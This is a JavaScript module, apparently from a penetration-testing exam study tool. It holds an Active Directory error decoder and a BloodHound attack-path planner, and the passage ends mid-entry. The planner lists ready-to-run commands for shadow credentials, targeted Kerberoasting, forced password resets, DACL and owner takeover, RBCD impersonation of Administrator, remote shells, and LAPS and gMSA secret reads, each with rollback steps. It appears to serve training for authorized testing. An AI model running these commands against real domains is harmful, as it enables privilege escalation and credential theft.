/* ===== AD Workbench — moved verbatim out of windows-strategy.js =====
   AD fast path, BloodHound edge planner, credential-material router,
   Rubeus router and the AD failure decoder live here now, next to the
   AD desk (ad-strategy.js) instead of inside the Windows privesc desk.
   No behaviour change: same code, same storage keys, same session fields.
   Load order: after linux-strategy, before ad-strategy. */
const AD_FAILURE_RULES=[
 {id:'pwned',ref:'ref-9-6-ad-attack-path-methodology-build-the-graph-don-t-just-run-tools',severity:'good',lane:'AUTHENTICATED + ADMIN',re:/Pwn3d!/i,title:'Is protocol par code execution available hai',meaning:'NetExec ne is account ko tested protocol/host ke liye administrative mark kiya hai.',next:'Exact account, host aur protocol record karo; matching remote client use karo aur turant whoami /all se naye token ka baseline lo.'},
 {id:'preauth-required',ref:'ref-9-4-kerberos-attacks',severity:'good',lane:'EXPECTED KERBEROS SIGNAL',re:/KDC_ERR_PREAUTH_REQUIRED/i,title:'KDC normal pre-authentication maang raha hai',meaning:'Ye response aam taur par confirm karta hai ki principal hai; isse khud AS-REP-roastable finding ya galat password sabit nahi hota.',next:'Authenticated request chalti rakho. User ko sirf tab AS-REP roastable samjho jab KDC bina pre-authentication ke material de.'},
 {id:'asrep-roastable',severity:'good',lane:'KERBEROS',ref:'ref-9-4-kerberos-attacks',re:/DONT_REQ_PREAUTH|does not require pre-auth|pre-auth.*disabled/i,title:'Account me pre-auth disabled hai — AS-REP roastable',meaning:'GetNPUsers ne bina pre-authentication ke material diya; ye positive AS-REP case hai, error nahi.',next:'Hash save karo, sirf tab offline crack karo jab wajah saaf ho, aur spray mat karo.'},
 {id:'locked',ref:'ref-9-0b-ad-ten-case-sanity-map',severity:'bad',lane:'ACCOUNT STATE (account ki haalat)',re:/STATUS_ACCOUNT_LOCKED_OUT|NT_STATUS_ACCOUNT_LOCKED_OUT|account\s+(?:is\s+)?locked/i,title:'Account lock ho gaya',meaning:'Aur retries se haalat aur bigad sakti hai aur ye bhi chhup sakta hai ki secret valid tha ya nahi.',next:'Is principal ke saare attempts roko, tool/host/time record karo, dekho koi aur process retry to nahi kar raha, aur exam environment ka recovery path follow karo.'},
 {id:'disabled',ref:'ref-9-0b-ad-ten-case-sanity-map',severity:'bad',lane:'ACCOUNT STATE (account ki haalat)',re:/STATUS_ACCOUNT_DISABLED|NT_STATUS_ACCOUNT_DISABLED|KDC_ERR_CLIENT_REVOKED|account\s+(?:is\s+)?disabled/i,title:'Account disabled ya revoked hai',meaning:'Identity ko abhi authenticate karne ki permission nahi hai; protocol badalne se ye theek nahi hoga.',next:'Exact username/domain ek baar verify karo, retries roko, aur koi aur issued ya discovered identity dekho.'},
 {id:'password-state',severity:'warn',lane:'ACCOUNT STATE (account ki haalat)',re:/STATUS_PASSWORD_EXPIRED|STATUS_PASSWORD_MUST_CHANGE|KDC_ERR_KEY_EXPIRED|password\s+(?:has\s+)?expired|must\s+change\s+(?:the\s+)?password/i,title:'Password expire ho gaya ya badalna padega',meaning:'Diya gaya secret sahi ho sakta hai, lekin account policy normal logon rok rahi hai.',next:'Ise valid-but-restricted record karo. Tools ya credentials badalne se pehle mutation-safe recovery path kholo.',ref:'ref-9-4b-password-state-recovery'},
 {id:'clock',severity:'warn',lane:'TIME / KERBEROS',re:/KRB_AP_ERR_SKEW|clock\s+skew|KDC_ERR_NEVER_VALID/i,title:'Attacker aur domain ka time alag hai',meaning:'Time tolerance se bahar ho to Kerberos sahi credential bhi reject kar sakta hai.',next:'Sahi DC aur UTC offset confirm karo, uska time query karo, zaroorat ho tabhi Kali sync karo, phir wahi command bina badle retry karo.',ref:'ref-9-4a-rubeus-material-router'},
 {id:'ticket-key',severity:'warn',lane:'SPN / TICKET CONTEXT',re:/KRB_AP_ERR_MODIFIED|message\s+stream\s+modified/i,title:'Service ticket decrypt nahi ho paya',meaning:'Aam wajahen: galat hostname/SPN, duplicate SPN, stale ticket, ya ticket me likhe host se alag host par pahunchna.',next:'Target FQDN use karo, DNS/IP identity verify karo, stale ticket context purge ya replace karo, aur credential badalne se pehle fresh ticket request karo.',ref:'ref-9-4a-rubeus-material-router'},
 {id:'service-principal',severity:'warn',lane:'SPN / TARGET NAME',re:/KDC_ERR_S_PRINCIPAL_UNKNOWN|server\s+not\s+found\s+in\s+kerberos\s+database/i,title:'Service principal nahi mila',meaning:'KDC maangi gayi service/hostname combination ko pehchanta nahi hai.',next:'FQDN, DNS, SPN/service name aur asal target host verify karo. Known-valid password pehle mat badlo.',ref:'ref-9-4a-rubeus-material-router'},
 {id:'client-principal',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'warn',lane:'USER / DOMAIN FORMAT',re:/KDC_ERR_C_PRINCIPAL_UNKNOWN|client\s+not\s+found\s+in\s+kerberos\s+database|STATUS_NO_SUCH_USER|NT_STATUS_NO_SUCH_USER/i,title:'Client principal nahi mila',meaning:'User/domain/realm ki spelling ya account type galat hai.',next:'sAMAccountName vs UPN, DNS domain/realm, aur credential local hai ya domain — ye confirm karo. Phir ek baar theek karke try karo.'},
 {id:'realm-dns',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'warn',lane:'DNS / REALM',re:/KDC_ERR_WRONG_REALM|Cannot\s+find\s+KDC|cannot\s+contact\s+any\s+KDC|Name\s+or\s+service\s+not\s+known|Temporary\s+failure\s+in\s+name\s+resolution|Could\s+not\s+resolve|NXDOMAIN/i,title:'Domain, realm ya name resolution galat hai',meaning:'Client domain/service ko sahi controller se pakke taur par map nahi kar pa raha hai.',next:'Secret ko chhoone se pehle /etc/hosts ya DNS server, domain spelling, DC FQDN, SRV records aur -dc-ip/-ns arguments verify karo.'},
 {id:'transport',ref:'ref-14-2a-pivot-proof-ladder',severity:'warn',lane:'ROUTE / PORT / SERVICE',re:/No\s+route\s+to\s+host|Network\s+is\s+unreachable|Connection\s+refused|Connection\s+timed\s+out|timed\s+out\s+during\s+connect|Host\s+is\s+down|STATUS_NETWORK_UNREACHABLE/i,title:'Authentication se pehle transport fail ho gaya',meaning:'Credential par koi faisla mat lo, kyunki client expected service tak pahuncha hi nahi.',next:'Current host se reachability prove karo, route/tunnel/session confirm karo, exact port scan karo, aur connection direction verify karo.'},
 {id:'syntax',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'warn',lane:'TOOL / VERSION / DEPENDENCY',re:/unrecognized\s+arguments?|invalid\s+choice|unknown\s+option|ModuleNotFoundError|No\s+module\s+named|ImportError|command\s+not\s+found|not\s+recognized\s+as\s+an\s+internal\s+or\s+external\s+command|usage:\s/i,title:'Local command ya tool failure',meaning:'Isse target ka path galat sabit nahi hota; installed syntax, wrapper, dependency ya binary name alag hai.',next:'Installed -h/--help aur version chalao, Kali wrapper names aur collector generation verify karo, phir command theek karke ek baar retry karo.'},
 {id:'share',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'warn',lane:'SMB OBJECT',re:/STATUS_BAD_NETWORK_NAME|NT_STATUS_BAD_NETWORK_NAME|BAD_NETWORK_NAME/i,title:'Share name hai hi nahi',meaning:'SMB transport/authentication theek ho sakta hai; maanga gaya share galat hai ya available nahi hai.',next:'Pehle shares list karo, exact spelling rakho, phir jo share mila hai usse connect karo. Credential ko galat mat samjho.'},
 {id:'authorization',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'warn',lane:'AUTHORIZATION / LOGON RIGHT',re:/STATUS_ACCESS_DENIED|NT_STATUS_ACCESS_DENIED|STATUS_LOGON_TYPE_NOT_GRANTED|WinRMAuthorizationError|Access\s+is\s+denied|HTTP\s+401|HTTP\s+403|Unauthorized/i,title:'Service tak pahunche lekin access authorized nahi',meaning:'Authentication aur authorization alag hain. Account valid ho sakta hai, lekin use ye share, logon type, WinRM group/policy ya maanga gaya action allowed nahi hai.',next:'Credential ko SMB/LDAP ya native client se ek baar validate karo, groups/rights aur exact resource dekho, phir sirf wahi dusra exposed protocol try karo jo un rights se sahi banta ho.'},
 {id:'credentials',ref:'ref-9-4b-password-state-recovery',severity:'bad',lane:'AUTHENTICATION',re:/STATUS_LOGON_FAILURE|NT_STATUS_LOGON_FAILURE|KDC_ERR_PREAUTH_FAILED|invalid\s+credentials|Logon\s+failure|authentication\s+failed|NT_STATUS_WRONG_PASSWORD/i,title:'Authentication fail ho gaya',meaning:'Is endpoint ne di gayi identity/secret reject kar di, lekin formatting, local-vs-domain context aur account state ab bhi matter karte hain.',next:'Baar-baar retry roko. Smart quotes, username format, domain/local mode aur password kahan se aaya, ye check karo; phir zyada se zyada ek baar theek karke validate karo.'},
 {id:'auth-only',ref:'ref-9-0a-issued-domain-credential-first-ten-minutes',severity:'good',lane:'AUTHENTICATED — RIGHTS PATA NAHI',re:/\[\+\]/,title:'Authentication successful lagta hai',meaning:'Tested protocol ne credential accept kiya. Pwn3d! ya successful native action ke bina administrative/code-execution rights sabit nahi hote.',next:'Credential/host/protocol record karo, permitted shares ya LDAP data enumerate karo, aur remote access sirf wahan test karo jahan ports aur rights se wajah saaf ho.'}
];
function classifyAdFailure(value){
 const raw=String(value||'').trim();
 if(!raw)return{id:'empty',severity:'',lane:'WAITING (intezaar)',title:'Koi output nahi diya',meaning:'Exact error ya ek result line paste karo.',next:'Original capitalization/status code rakho aur ho sake to tool ka naam bhi shamil karo.'};
 const formatting=unicodeProblems(raw);if(formatting.length)return{id:'unicode',severity:'bad',lane:'COMMAND TEXT',title:'Risky Unicode formatting mili',meaning:`Mila: ${formatting.join(', ')}. Command sahi dikh sakta hai jabki shell/tool ko alag characters mil rahe hon.`,next:'Saaf ki hui copy use karo, zaroorat pade to secrets dobara type karo, aur target debug karne se pehle wahi hypothesis retry karo.'};
 const clean=sanitizeUnicode(raw);for(const rule of AD_FAILURE_RULES){if(rule.id==='auth-only'&&/\n/.test(clean))continue;rule.re.lastIndex=0;if(rule.re.test(clean))return rule}
 return{id:'unknown',severity:'warn',lane:'UNCLASSIFIED (pehchana nahi)',title:'Koi known signature match nahi hua',meaning:'Unknown error se credential ya exploit ka faisla mat lo.',next:'Poora command/output bacha ke rakho, pehla/root error padho, local help/version chalao, aur DNS, time, route, authentication aur authorization alag-alag verify karo.'};
}
function renderAdFailureDecoder(){const box=$('#adFailureResult');if(!box)return;const r=classifyAdFailure($('#adFailureInput')?.value||'');box.className='adDecoderResult '+(r.severity||'');const jump=r.ref?'<button class="btn" type="button" data-ad-ref="'+esc(r.ref)+'">Recovery reference kholo →</button>':'';box.innerHTML='<span class="adLane">'+esc(r.lane)+'</span><h3>'+esc(r.title)+'</h3><p><b>Matlab:</b> '+esc(r.meaning)+'</p><p><b>Agla step:</b> '+esc(r.next)+'</p>'+jump;const b=box.querySelector('[data-ad-ref]');if(b)b.addEventListener('click',()=>openRef(r.ref))}

const AD_FAST_STEPS=['context','auth','visibility','graph'];
const AD_EDGE_PLANS=[
 {id:'generic-user',label:'GenericAll / GenericWrite → user',target:'User',risk:'medium',summary:'User par full/generic write sirf possible paths ka menu hai, command nahi. Sabse kam disturbance wali reversible branch chuno jiske prerequisites tum prove kar sako.',prereq:`Confirm karo ki edge source wahi credential/session hai jo tum abhi control karte ho.
Confirm karo EDGE_TARGET ek user hai aur uske attributes dekho.
Shadow Credentials ke liye: Windows Server 2016+ schema/DC aur working PKINIT/CA.
Targeted Kerberoast ke liye: writable servicePrincipalName aur crackable target password ab bhi chahiye.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr sAMAccountName,userAccountControl,servicePrincipalName,msDS-KeyCredentialLink
# Pre-state pehle SAVE karo, aur auto se pehle maujood DeviceID(s) record karo:
certipy shadow list -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP" | tee "shadow-pre-$EDGE_TARGET.txt"
# auto jo DeviceID add karta hai, baad me sirf wahi hata sakte ho; saari keys kabhi clear mat karo.`,action:`# PKINIT prerequisites prove hon to reversible pehla option:
certipy shadow auto -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP"
# Kuch aur karne se pehle auto ka print kiya DeviceID $DEVICE_ID me record karo.
export DEVICE_ID='<device-id-printed-by-auto>'`,verify:`# Certipy ka diya ccache/hash save karo, phir sirf justified services par validate karo.
klist
nxc smb "$DC_IP" -u "$EDGE_TARGET" -H "$NT_HASH" -d "$DOMAIN"
# Run ke baad verify karo: dobara list karo aur saved pre-state file se compare karo.
certipy shadow list -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP" | tee "shadow-post-$EDGE_TARGET.txt"
diff "shadow-pre-$EDGE_TARGET.txt" "shadow-post-$EDGE_TARGET.txt" || true`,rollback:`# Ye mat samjho ki shadow auto ne apni add ki key hata di — pehle list se verify karo.
certipy shadow list -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP"
# Agar auto ka add kiya DeviceID ab bhi maujood hai, to sirf wahi recorded device ID hatao; saari keys kabhi clear mat karo.
certipy shadow remove -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -device-id "$DEVICE_ID" -dc-ip "$DC_IP"`,caveat:'Seedha password reset par mat kudo. Reset ka clean rollback nahi hota jab tak original password pata na ho, aur ye service account tod sakta hai.'},
 {id:'write-spn',label:'WriteSPN → user',target:'User',risk:'medium',summary:'Temporarily ek SPN add karo, ek TGS request karo, aur wahi exact temporary SPN hatao. Result ab bhi offline crack karna padega.',prereq:`Controlled source se is exact user tak WriteSPN/GenericWrite/GenericAll confirm karo.
DNS/time/Kerberos verify karo aur ye bhi ki EDGE_TARGET sirf sAMAccountName hai.
Kisi bhi write se pehle existing servicePrincipalName values record karo.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr servicePrincipalName
targetedKerberoast.py -h | sed -n '1,120p'`,action:`targetedKerberoast.py -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" --dc-ip "$DC_IP" --request-user "$EDGE_TARGET" --only-abuse -o targeted-kerberoast.txt`,verify:`test -s targeted-kerberoast.txt && sed -n '1p' targeted-kerberoast.txt
hashcat --identify targeted-kerberoast.txt
# servicePrincipalName dobara padho aur saved pre-state se compare karo.`,rollback:`# targetedKerberoast apna add kiya temporary SPN hata deta hai.
bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr servicePrincipalName
# Agar values alag hon, to local tool help dekhne ke baad sirf exact temporary value restore karo.`,caveat:'Returned TGS evidence hai, password nahi. Pehle se jo SPNs hain, unhe overwrite ya clear mat karo.'},
 {id:'add-member',label:'AddMember / GenericAll → group',target:'Group',risk:'medium',summary:'Sirf controlled principal ko exact group me add karo, fresh token/session lo, naya access prove karo, phir wahi ek membership hatao.',prereq:`Confirm karo destination intended group hai, milte-julte naam wala object nahi.
Confirm karo source principal ke paas us group par AddMember/GenericWrite/GenericAll hai.
Current member list save karo aur change ke baad fresh logon/token ka plan banao.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr member`,action:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" add groupMember "$EDGE_TARGET" "$CONTROLLED_PRINCIPAL"`,verify:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get membership "$CONTROLLED_PRINCIPAL"
# whoami /groups check karne se pehle fresh logon/session shuru karo; purane token ko group nahi milega.`,rollback:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" remove groupMember "$EDGE_TARGET" "$CONTROLLED_PRINCIPAL"
# Member list dobara padho aur restoration ka proof sambhalo.`,caveat:'Group membership directory state badalti hai aur purane access tokens automatically refresh nahi hote.'},
 {id:'force-password',label:'ForceChangePassword → user',target:'User',risk:'high',summary:'Target password sirf tab reset karo jab koi safer proven branch na ho aur resulting identity zaroori ho.',prereq:`Exact ForceChangePassword edge aur target user confirm karo.
Check karo user service/task/application identity to nahi hai.
NEW_PASS locally define karo aur record karo ki purana password pata nahi hai.
Ise disruptive aur potentially irreversible samjho.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr sAMAccountName,userAccountControl,pwdLastSet,servicePrincipalName`,action:`export NEW_PASS='replace-with-compliant-one-time-password'
bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" set password "$EDGE_TARGET" "$NEW_PASS"`,verify:`nxc smb "$DC_IP" -u "$EDGE_TARGET" -p "$NEW_PASS" -d "$DOMAIN"
nxc ldap "$DC_IP" -u "$EDGE_TARGET" -p "$NEW_PASS" -d "$DOMAIN"`,rollback:`# Original password pata na ho to KOI SAFE GENERIC ROLLBACK NAHI hai.
# Purani value invent mat karo aur sirf cleanup ke liye doosra reset mat karo.
# Exact change, time, target aur operational impact record karo.`,caveat:'High-risk mutation: password reset services, scheduled tasks, applications aur candidate environment tod sakta hai.'},
 {id:'write-dacl',label:'WriteDacl → object',target:'Koi bhi AD object',risk:'high',summary:'Poori DACL backup karo, ek controlled principal ko sirf ek minimum required right do, validate karo, phir saved descriptor restore karo.',prereq:`Confirm karo WriteDacl exact target object aur source principal par apply hota hai.
Sirf ek supported minimum right chuno: WriteMembers, ResetPassword, DCSync ya justified custom GUID.
impacket-dacledit -h chalao aur generated backup filename save karo.`,read:`impacket-dacledit -action read -principal "$CONTROLLED_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
impacket-dacledit -action backup -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"`,action:`export MINIMUM_RIGHT='WriteMembers'
impacket-dacledit -action write -rights "$MINIMUM_RIGHT" -principal "$CONTROLLED_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"`,verify:`impacket-dacledit -action read -principal "$CONTROLLED_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
# Phir resulting right ke liye alag plan use karo; ye mat samjho ki kaam ho gaya.`,rollback:`# Backup step ka print kiya ASAL filename use karo — literal dacledit-YYYYMMDD-HHMMSS.bak kabhi exist nahi karega.
ls -t dacledit-*.bak
export DACL_BACKUP='dacledit-<actual-timestamp-from-backup-step>.bak'
impacket-dacledit -action restore -file "$DACL_BACKUP" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
# Dobara padho aur original output se compare karo.`,caveat:'Galat file se restore karne par legitimate changes overwrite ho sakte hain. Backup filename ko exact target aur timestamp se jodo.'},
 {id:'write-owner',label:'WriteOwner → object',target:'Koi bhi AD object',risk:'high',summary:'Ownership DACL modification enable karti hai; ye khud desired downstream action nahi deti. Badalne se pehle original owner record karo.',prereq:`Exact WriteOwner edge aur object confirm karo.
ORIGINAL_OWNER exactly padho aur record karo.
Write karne se pehle minimum DACL grant aur dono restoration steps ka plan banao.`,read:`impacket-owneredit -action read -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
# Aage badhne se pehle reported owner ko ORIGINAL_OWNER me copy karo.`,action:`impacket-owneredit -action write -new-owner "$CONTROLLED_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
# Ab WriteDacl plan follow karo; ownership sirf bridge hai.`,verify:`impacket-owneredit -action read -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
impacket-dacledit -action read -principal "$CONTROLLED_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"`,rollback:`# Pehle backed-up DACL restore karo, phir exact original owner restore karo.
impacket-owneredit -action write -new-owner "$ORIGINAL_OWNER" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
impacket-owneredit -action read -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"`,caveat:'owneredit me read/write actions hain, automatic restore action nahi. Recorded original owner mandatory hai.'},
 {id:'shadow',label:'AddKeyCredentialLink → user/computer',target:'User ya computer',risk:'medium',summary:'Exact-device Shadow Credentials workflow sirf tab use karo jab schema/DC aur PKINIT prerequisites prove ho jayen.',prereq:`Confirm karo EDGE_TARGET hi AddKeyCredentialLink ka destination hai.
DC/schema functionality ko msDS-KeyCredentialLink support karna chahiye (2016+).
PKINIT ko suitable certificate authority path chahiye.
Modification se pehle existing key list save karo.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object '' --attr domainControllerFunctionality
# Pre-state pehle SAVE karo, aur auto se pehle maujood DeviceID(s) record karo:
certipy shadow list -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP" | tee "shadow-pre-$EDGE_TARGET.txt"`,action:`certipy shadow auto -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP"
# Kuch aur karne se pehle auto ka print kiya DeviceID $DEVICE_ID me record karo.
export DEVICE_ID='<device-id-printed-by-auto>'`,verify:`# Diya gaya credential material save karo, phir run ke baad pre-state se verify karo.
certipy shadow list -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -dc-ip "$DC_IP" | tee "shadow-post-$EDGE_TARGET.txt"
diff "shadow-pre-$EDGE_TARGET.txt" "shadow-post-$EDGE_TARGET.txt" || true
klist`,rollback:`# Ye mat samjho ki auto ne apni inserted key hata di — pehle list se verify karo. Agar auto ka add kiya DeviceID ab bhi maujood hai, to sirf wahi recorded device ID hatao:
certipy shadow remove -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -account "$EDGE_TARGET" -device-id "$DEVICE_ID" -dc-ip "$DC_IP"
# Pehle se maujood keys wale target par clear kabhi use mat karo.`,caveat:'PKINIT failure ACL edge ko disprove nahi karta. Schema, CA, DNS, time aur tool version alag-alag diagnose karo.'},
 {id:'rbcd',label:'AllowedToAct / AddAllowedToAct → computer',target:'Computer',risk:'high',summary:'RBCD ke liye SPN wala controlled service account, exact target computer, compatible impersonated user aur target FQDN/service se match karta service ticket chahiye.',prereq:`Confirm karo EDGE_TARGET target computer account hai aur CONTROLLED_COMPUTER $ par khatm hota hai.
Controlled computer/service account ko SPN aur known password/hash chahiye.
Target ko RBCD support karna chahiye (Windows Server 2012+).
Protected Users ya delegation se restricted accounts ko impersonate mat karo.`,read:`impacket-rbcd -action read -delegate-to "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$CONTROLLED_COMPUTER" --attr servicePrincipalName`,action:`impacket-rbcd -action write -delegate-from "$CONTROLLED_COMPUTER" -delegate-to "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
impacket-getST -spn "cifs/$TARGET_HOST" -impersonate Administrator -dc-ip "$DC_IP" "$DOMAIN/$CONTROLLED_COMPUTER"`,verify:`export KRB5CCNAME='/absolute/path/printed-by-getST.ccache'
klist
impacket-smbclient -k -no-pass "$DOMAIN/Administrator@$TARGET_HOST"`,rollback:`impacket-rbcd -action remove -delegate-from "$CONTROLLED_COMPUTER" -delegate-to "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
impacket-rbcd -action read -delegate-to "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"
# Jab doosre legitimate delegates maujood hon to flush kabhi use mat karo.`,caveat:'Ticket ki service aur FQDN usi service se match karne chahiye jo tum asal me use kar rahe ho. cifs ticket WinRM ya kisi aur SPN ko prove nahi karta.'},
 {id:'admin-to',label:'AdminTo → computer',target:'Computer',risk:'low',summary:'AdminTo graph me local administrative control prove karta hai; execution ab bhi reachability, service state, policy aur chune hue protocol se bane token par depend karta hai.',prereq:`Confirm karo source identity abhi usable hai aur edge fresh hai.
TARGET_HOST ko intended IP par resolve karo.
Sirf relevant remote-management ports aur account format check karo.`,read:`getent hosts "$TARGET_HOST"
nmap -Pn -n -p 135,139,445,3389,5985,5986 "$TARGET_HOST" -oA "access-$TARGET_HOST"
nxc smb "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"`,action:`# EK exposed/authorized protocol chuno; teeno blindly mat chalao.
evil-winrm -i "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS"
impacket-wmiexec "$DOMAIN/$AUTH_USER@$TARGET_HOST"
impacket-psexec "$DOMAIN/$AUTH_USER@$TARGET_HOST"`,verify:`whoami /all
hostname
ipconfig
# Exact protocol record karo, kyunki wahi token/session behavior tay karta hai.`,rollback:`exit
# Koi directory mutation nahi. Session band karo aur sirf apne banaye temporary payloads hatao.`,caveat:'SMB authentication ho jana remote code execution nahi hai. Pwn3d! sirf us protocol/host ka evidence hai, har jagah ki guarantee nahi.'},
 {id:'psremote',label:'CanPSRemote → computer',target:'Computer',risk:'low',summary:'Edge PowerShell remoting rights dikhata hai. Ye elevated token ya local-administrator access ki guarantee nahi deta.',prereq:`TCP 5985/5986 reachability aur TARGET_HOST identity confirm karo.
Credential ko WinRM se ek baar validate karo.
Constrained endpoints/JEA ya non-admin token capabilities badal sakte hain, ye expect karo.`,read:`nmap -Pn -n -p 5985,5986 "$TARGET_HOST" -oA "winrm-$TARGET_HOST"
nxc winrm "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"`,action:`evil-winrm -i "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS"`,verify:`whoami /all
hostname
$ExecutionContext.SessionState.LanguageMode`,rollback:`exit
# Koi AD mutation nahi. Sirf wahi files hatao jo tumne saaf taur par transfer ki thin.`,caveat:'Chalta hua WinRM shell low privilege ka ho sakta hai. Usi exact session me Windows baseline dobara chalao.'},
 {id:'rdp',label:'CanRDP → computer',target:'Computer',risk:'low',summary:'CanRDP relevant logon right/group relationship dikhata hai, lekin Network Level Authentication, reachability aur local policy ab bhi session rok sakte hain.',prereq:`TCP 3389 aur TARGET_HOST identity confirm karo.
Validate karo credential domain hai ya local.
Successful RDP logon se administrative rights assume mat karo.`,read:`nmap -Pn -n -p 3389 "$TARGET_HOST" -oA "rdp-$TARGET_HOST"
nxc rdp "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"`,action:`# Kali par xfreerdp3 ya xfreerdp ho sakta hai; pehle local -h confirm karo.
xfreerdp3 /v:"$TARGET_HOST" /u:"$AUTH_USER" /p:"$AUTH_PASS" /d:"$DOMAIN" /cert:tofu`,verify:`whoami /all
hostname
ipconfig`,rollback:`logoff
# Client band karo; koi directory mutation nahi hota.`,caveat:'Desktop session alag logon/token/profile context banata hai. Use SMB ya WinRM jaisa mat maano — dobara enumerate karo.'},
 {id:'laps',label:'ReadLAPSPassword → computer',target:'Computer',risk:'medium',summary:'Managed local administrator credential sirf exact computer object ke liye padho, phir use local credential ki tarah use karo — domain ki tarah nahi.',prereq:`Confirm karo ReadLAPSPassword EDGE_TARGET par apply hota hai aur us computer object ko TARGET_HOST se map karo.
LDAPS sirf tab use karo jab environment maange.
Result ko secret samjho aur unrelated hosts par spray mat karo.`,read:`impacket-GetLAPSPassword "$DOMAIN/$AUTH_USER" -dc-ip "$DC_IP" -computer "$EDGE_TARGET"
# Agar DC naya path enforce kare, to -h dekho aur -ldaps ke saath dobara try karo.`,action:`export LAPS_USER='Administrator'
export LAPS_PASS='paste-exact-returned-secret'
nxc smb "$TARGET_HOST" -u "$LAPS_USER" -p "$LAPS_PASS" --local-auth`,verify:`# Pwn3d! matching SMB execution method ko justify kar sakta hai; [+] sirf auth prove karta hai.
nxc smb "$TARGET_HOST" -u "$LAPS_USER" -p "$LAPS_PASS" --local-auth --shares`,rollback:`unset LAPS_PASS
# LAPS padhne se AD mutate nahi hota. Zaroori exam evidence surakshit rakhte hue, jab plaintext copies ki zaroorat na rahe to unhe hata do.`,caveat:'LAPS credentials per computer hote hain aur rotate hote hain. Ek host ka password dusre par chalega, ye mat maano.'},
 {id:'gmsa',label:'ReadGMSAPassword → gMSA',target:'gMSA',risk:'medium',summary:'gMSA material LDAP se lo, exact account pehchano aur sirf wahi services test karo jo uske SPNs ya graph path se sahi banti hon.',prereq:`Confirm karo ReadGMSAPassword current principal aur exact gMSA par apply hota hai.
Account name uske trailing $ ke saath use karo.
Returned hash use karne se pehle uske SPNs aur intended host/service record karo.`,read:`bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr sAMAccountName,servicePrincipalName,msDS-ManagedPassword`,action:`nxc ldap "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" --gmsa`,verify:`export GMSA_HASH='paste-exact-returned-ntlm'
